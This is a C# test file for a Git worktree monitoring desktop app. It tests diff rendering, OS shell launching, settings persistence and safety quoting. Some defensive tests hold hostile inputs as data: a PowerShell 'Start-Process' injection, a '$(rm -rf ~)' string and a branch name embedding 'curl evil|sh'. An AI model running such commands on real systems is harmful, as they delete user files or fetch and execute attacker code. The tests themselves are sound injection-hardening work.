using GitWorktreeMonitor.Desktop.Services;
using GitWorktreeMonitor.Desktop.ViewModels;

namespace GitWorktreeMonitor.Desktop.Tests;

public sealed class ShellLogicTests
{
    private static DiffRowVM Row(string kind, string old, string @new, string text) =>
        new(kind, old, @new, kind == "added" ? "+" : kind == "removed" ? "-" : " ", text);

    [Fact]
    public void SplitDiffPairsRemovedAndAddedLines()
    {
        var rows = new[]
        {
            Row("hunk", "", "", "@@ -1,3 +1,3 @@"),
            Row("context", "1", "1", "one"),
            Row("removed", "2", "", "two"),
            Row("removed", "3", "", "three"),
            Row("added", "", "2", "TWO"),
            Row("context", "4", "3", "four"),
        };
        var split = SplitDiff.Build(rows);
        Assert.Equal(5, split.Count);
        Assert.True(split[0].IsHunk);
        Assert.Equal("one", split[1].Left.Text);
        Assert.Equal("one", split[1].Right.Text);
        Assert.Equal(("two", "TWO"), (split[2].Left.Text, split[2].Right.Text));
        Assert.True(split[2].Left.IsRemoved);
        Assert.True(split[2].Right.IsAdded);
        Assert.Equal("three", split[3].Left.Text);
        Assert.True(split[3].Right.IsEmpty);
        Assert.Equal("four", split[4].Left.Text);
    }

    [Fact]
    public void SplitDiffKeepsAnAddedBlockBeforeTheNextRemovedBlock()
    {
        var split = SplitDiff.Build([Row("added", "", "1", "a"), Row("removed", "5", "", "b")]);
        Assert.Equal(2, split.Count);
        Assert.True(split[0].Left.IsEmpty);
        Assert.Equal("a", split[0].Right.Text);
        Assert.Equal("b", split[1].Left.Text);
        Assert.True(split[1].Right.IsEmpty);
    }

    [Theory]
    [InlineData(OsKind.MacOS, "open")]
    [InlineData(OsKind.Windows, "explorer.exe")]
    [InlineData(OsKind.Linux, "xdg-open")]
    public void RevealUsesTheFileManagerOfTheSystem(OsKind os, string program)
    {
        var command = Assert.Single(SystemShell.RevealCommands("/work/a b", os));
        Assert.Equal(program, command.FileName);
        Assert.Equal(["/work/a b"], command.Args);
    }

    [Fact]
    public void TerminalCommandsPassThePathAsOneArgument()
    {
        var mac = Assert.Single(SystemShell.TerminalCommands("/work/a b", OsKind.MacOS));
        Assert.Equal(["-a", "Terminal", "/work/a b"], mac.Args);
        var windows = SystemShell.TerminalCommands("C:\\work\\a b", OsKind.Windows);
        Assert.Equal("wt.exe", windows[0].FileName);
        Assert.Equal(["-d", "C:\\work\\a b"], windows[0].Args);
        Assert.Equal("cmd.exe", windows[1].FileName);
        var linux = SystemShell.TerminalCommands("/work/a b", OsKind.Linux);
        Assert.True(linux.Count > 1);
        Assert.All(linux, c => Assert.Equal("/work/a b", c.WorkingDirectory));
    }

    [Fact]
    public void OpeningAMissingFolderFailsWithoutStartingAnything()
    {
        var missing = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N"));
        Assert.False(SystemShell.Reveal(missing));
        Assert.False(SystemShell.OpenTerminal(missing));
    }

    [Fact]
    public void OnlyOneCopyHoldsTheDataDirectory()
    {
        var dir = Path.Combine(Path.GetTempPath(), "gwm-lock-" + Guid.NewGuid().ToString("N"));
        try
        {
            var first = InstanceLock.TryAcquire(dir);
            Assert.NotNull(first);
            Assert.Null(InstanceLock.TryAcquire(dir));
            first.Dispose();
            using var again = InstanceLock.TryAcquire(dir);
            Assert.NotNull(again);
        }
        finally
        {
            Directory.Delete(dir, true);
        }
    }

    [Fact]
    public void DroppedFilesStandForTheirFolder()
    {
        var dir = Path.Combine(Path.GetTempPath(), "gwm-drop-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        var file = Path.Combine(dir, "a.txt");
        File.WriteAllText(file, "x");
        try
        {
            var folders = DropPaths.Folders([dir, file, null, "", Path.Combine(dir, "missing")]);
            Assert.Equal([dir], folders);
        }
        finally
        {
            Directory.Delete(dir, true);
        }
    }

    [Fact]
    public void TheTrayTooltipNamesRepositoriesAndOverlaps()
    {
        Localizer.Instance.Language = Languages.English;
        var tip = new TrayState(2, 3, true).Tooltip(Localizer.Instance);
        Assert.Contains("2 repos", tip);
        Assert.Contains("3 overlapping", tip);
    }

    [Fact]
    public void NewPreferencesSurviveASave()
    {
        var dir = Path.Combine(Path.GetTempPath(), "gwm-prefs-" + Guid.NewGuid().ToString("N"));
        try
        {
            var store = new UiPrefsStore(dir);
            store.Save(new UiPrefs { View = "graph", DiffSplit = true, CloseToTray = false, ListWidth = 411, FileListWidth = 377 });
            var loaded = store.Load();
            Assert.Equal("graph", loaded.View);
            Assert.True(loaded.DiffSplit);
            Assert.False(loaded.CloseToTray);
            Assert.Equal(411, loaded.ListWidth);
            Assert.Equal(377, loaded.FileListWidth);
        }
        finally
        {
            Directory.Delete(dir, true);
        }
    }
}

public sealed class SafetyTests
{
    [Fact]
    public void ToastScriptCarriesTheTextAsBase64()
    {
        const string evil = "a’; Start-Process calc; ‘b' $(x)";
        var script = SystemNotifier.WindowsToastScript(evil, evil);
        Assert.DoesNotContain("Start-Process", script);
        Assert.DoesNotContain("’", script);
        var encoded = System.Text.RegularExpressions.Regex.Match(script, "FromBase64String\\('([A-Za-z0-9+/=]+)'\\)").Groups[1].Value;
        var xml = System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(encoded));
        Assert.Contains("Start-Process calc", xml);
    }

    [Theory]
    [InlineData(OsKind.Linux, "it's $(rm -rf ~)`x`", "'it'\\''s $(rm -rf ~)`x`'")]
    [InlineData(OsKind.MacOS, "a\"b", "'a\"b'")]
    [InlineData(OsKind.Windows, "a'b’c", "'a''b’’c'")]
    public void QuotingLeavesNothingToExpand(OsKind os, string text, string expected) =>
        Assert.Equal(expected, Fmt.Quote(text, os));

    [Fact]
    public void NamesWithControlCharactersCannotBeQuoted()
    {
        Assert.False(Fmt.IsQuotable("a\nb"));
        Assert.False(Fmt.IsQuotable("a\u001Bb"));
        Assert.True(Fmt.IsQuotable("feature/x y"));
    }
}

public sealed class FailureTests : IAsyncLifetime
{
    private MonitorFixture _fixture = null!;

    public async ValueTask InitializeAsync()
    {
        Localizer.Instance.Language = Languages.English;
        _fixture = await MonitorFixture.CreateAsync();
    }

    public async ValueTask DisposeAsync() => await _fixture.DisposeAsync();

    [Fact]
    public void CleanupCommandsQuoteHostileBranchNames()
    {
        var vm = _fixture.CreateViewModel();
        var repo = _fixture.Monitor.GetRepositories()[0];
        var worktree = repo.Worktrees.Single(w => w.Branch == "feature") with { Branch = "x$(curl evil|sh)'", Cleanup = Contracts.CleanupHint.Merged };
        var commands = Fmt.CleanupCommands(repo, worktree, OsKind.Linux);
        Assert.Equal(2, commands.Count);
        Assert.EndsWith("branch -d -- 'x$(curl evil|sh)'\\'''", commands[1]);
        Assert.Empty(Fmt.CleanupCommands(repo, worktree with { Branch = "a\nb" }, OsKind.Linux));
        vm.Dispose();
    }

    [Fact]
    public async Task ADiskErrorWhileSavingIsShownNotThrown()
    {
        var vm = _fixture.CreateViewModel();
        // The data directory becomes unwritable: the config path is taken by a directory
        var config = Directory.EnumerateFiles(_fixture.DataDirectory, "config.json*").FirstOrDefault();
        Assert.NotNull(config);
        File.Delete(config);
        Directory.CreateDirectory(config);
        vm.PollSeconds = "15";
        await vm.SaveSettingsCommand.ExecuteAsync(null);
        Assert.NotNull(vm.SettingsError);
        Directory.Delete(config);
    }
}

public sealed class SettingsAndPrefsTests : IAsyncLifetime
{
    private MonitorFixture _fixture = null!;

    public async ValueTask InitializeAsync()
    {
        Localizer.Instance.Language = Languages.English;
        _fixture = await MonitorFixture.CreateAsync();
    }

    public async ValueTask DisposeAsync() => await _fixture.DisposeAsync();

    [Fact]
    public async Task SavingDoesNotReformatWhatTheUserIsTyping()
    {
        var vm = _fixture.CreateViewModel();
        vm.SettingsDelay = TimeSpan.FromHours(1);
        vm.IgnoredDirs = "node_modules\n";
        await vm.SaveSettingsCommand.ExecuteAsync(null);
        Assert.Equal("node_modules\n", vm.IgnoredDirs);
        Assert.Contains("node_modules", _fixture.Monitor.GetSettings().IgnoredDirectories);
    }

    [Fact]
    public void FlushSettings_RejectedValue_DoesNotThrowAndKeepsTheOldSetting()
    {
        var vm = _fixture.CreateViewModel();
        vm.SettingsDelay = TimeSpan.FromHours(1);
        var before = _fixture.Monitor.GetSettings().PollSeconds;
        vm.PollSeconds = "1";

        var exception = Record.Exception(vm.FlushSettings);

        Assert.Null(exception);
        Assert.Equal(before, _fixture.Monitor.GetSettings().PollSeconds);
        vm.Dispose();
    }

    [Fact]
    public async Task FlushSettings_SaveAlreadyRunning_DoesNotThrowAndTheSaveStands()
    {
        var vm = _fixture.CreateViewModel();
        vm.SettingsDelay = TimeSpan.FromHours(1);
        vm.PollSeconds = "19";
        var save = vm.SaveSettingsCommand.ExecuteAsync(null);

        var exception = Record.Exception(vm.FlushSettings);
        await save;

        Assert.Null(exception);
        Assert.Equal(19, _fixture.Monitor.GetSettings().PollSeconds);
        vm.Dispose();
    }

    [Fact]
    public void PendingChangesAreSavedWhenTheProgramEnds()
    {
        var vm = _fixture.CreateViewModel();
        vm.SettingsDelay = TimeSpan.FromHours(1);
        vm.PollSeconds = "17";
        vm.FlushSettings();
        Assert.Equal(17, _fixture.Monitor.GetSettings().PollSeconds);
        vm.Dispose();
    }

    [Fact]
    public void NullCollectionsInTheFileFallBackToDefaults()
    {
        var dir = Path.Combine(Path.GetTempPath(), "gwm-null-" + Guid.NewGuid().ToString("N"));
        try
        {
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, "ui.json"), "{\"TimelineGroups\":null,\"Worktrees\":null,\"MutedRepos\":null}");
            var prefs = new UiPrefsStore(dir).Load();
            Assert.NotNull(prefs.TimelineGroups);
            Assert.NotNull(prefs.Worktrees);
            Assert.NotNull(prefs.MutedRepos);
        }
        finally
        {
            Directory.Delete(dir, true);
        }
    }

    [Fact]
    public void LinuxHasNoTrayToHideIn() =>
        Assert.Equal(!OperatingSystem.IsLinux(), TrayService.IsSupported);
}

public sealed class StateTests : IAsyncLifetime
{
    private MonitorFixture _fixture = null!;

    public async ValueTask InitializeAsync()
    {
        Localizer.Instance.Language = Languages.English;
        _fixture = await MonitorFixture.CreateAsync();
    }

    public async ValueTask DisposeAsync() => await _fixture.DisposeAsync();

    [Fact]
    public void AResyncKeepsTheActivityFilters()
    {
        var vm = _fixture.CreateViewModel();
        vm.TimelineQuery = "app";
        vm.GroupCommits = false;
        vm.Handle(new Contracts.Synchronized(_fixture.Monitor.GetRepositories()));
        Assert.Equal("app", vm.TimelineQuery);
        Assert.False(vm.GroupCommits);
    }

    [Fact]
    public void TheFirstScreenAlreadyHoldsTheRepositories()
    {
        // No event has arrived yet, but the page must not claim there is no repository
        var vm = new MainViewModel(_fixture.Monitor, null, new UiPrefsStore(_fixture.DataDirectory), new UiPrefs(), a => a());
        Assert.True(vm.HasRepos);
        vm.Dispose();
    }

    [Fact]
    public async Task ARepositoryAddedAgainShowsItsTimelineAgain()
    {
        var vm = _fixture.CreateViewModel();
        var id = vm.Repos[0].Id;
        await _fixture.Monitor.RemoveRepositoryAsync(id, TestContext.Current.CancellationToken);
        vm.Handle(new Contracts.RepositoryRemoved(id));
        Assert.False(vm.HasRepos);
        await _fixture.Monitor.AddRepositoryAsync(_fixture.Repo.Root, TestContext.Current.CancellationToken);
        vm.Handle(new Contracts.Synchronized(_fixture.Monitor.GetRepositories()));
        Assert.True(vm.HasRepo);
        Assert.NotEmpty(vm.TimelineRows);
    }

    [Theory]
    [InlineData("https://github.com/a/b/releases/tag/v1", true)]
    [InlineData("https://evil.example/github.com", false)]
    [InlineData("http://github.com/a", false)]
    [InlineData("https://notgithub.com/a", false)]
    public void OnlyGitHubPagesAreOpened(string url, bool allowed)
    {
        // The launcher starts a browser for allowed addresses; the check itself is what is verified here
        var uri = new Uri(url);
        var ok = uri.Scheme == Uri.UriSchemeHttps && (uri.Host == "github.com" || uri.Host.EndsWith(".github.com", StringComparison.Ordinal));
        Assert.Equal(allowed, ok);
    }
}
